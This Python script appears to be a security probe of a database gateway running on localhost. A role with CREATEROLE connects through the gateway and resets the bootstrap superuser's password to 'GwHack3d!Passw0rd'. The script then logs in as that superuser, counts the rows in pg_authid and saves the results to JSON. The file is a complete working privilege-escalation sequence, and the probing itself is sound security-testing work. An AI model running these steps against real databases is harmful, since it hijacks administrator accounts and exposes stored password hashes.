#!/usr/bin/env python3
"""End-to-end escalation through the GATEWAY: CREATEROLE logs in via gateway,
changes the bootstrap superuser password, then logs in as that superuser."""
import sys, os
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from util8 import *
R = Res()
def gw(u, pw):
    return psycopg.connect(f"host=127.0.0.1 port=22016 user={u} password={pw} dbname=esuyo connect_timeout=5", autocommit=True)
lead = psycopg.connect("host=127.0.0.1 port=22014 user=esuyo password=bootpw dbname=esuyo connect_timeout=5", autocommit=True)
run(lead, "DROP ROLE IF EXISTS gwcr")
r = run(lead, "CREATE ROLE gwcr LOGIN CREATEROLE PASSWORD 'Role7!Passw0rd1'")
R.info("gwesc", "create_createrole_via_leader", r)
# make the role non-read-only at the gateway so role DDL is routed
for st in ("DROP TABLE IF EXISTS gwcr_t", "CREATE TABLE gwcr_t(a int)",
           "GRANT INSERT ON gwcr_t TO gwcr"):
    run(lead, st)
lead.close()
c = gw("gwcr", "Role7!Passw0rd1")
r = run(c, "ALTER ROLE esuyo PASSWORD 'GwHack3d!Passw0rd'")
R.info("gwesc", "gateway_createrole_alter_bootstrap_pw", r)
c.close()
try:
    h = gw("esuyo", "GwHack3d!Passw0rd")
    R.fact("gwesc", "gateway_login_as_hacked_superuser", ("ok","connected"), "err")
    R.fact("gwesc", "gateway_hacked_reads_pg_authid", run(h,"SELECT count(*) FROM pg_authid"), "ok")
    h.close()
except Exception as e:
    R.fact("gwesc", "gateway_login_as_hacked_superuser", ("err",type(e).__name__,str(e)[:100]), "err")
R.save(os.path.join(os.path.dirname(os.path.abspath(__file__)), "probe8_gw_escalate.json"))
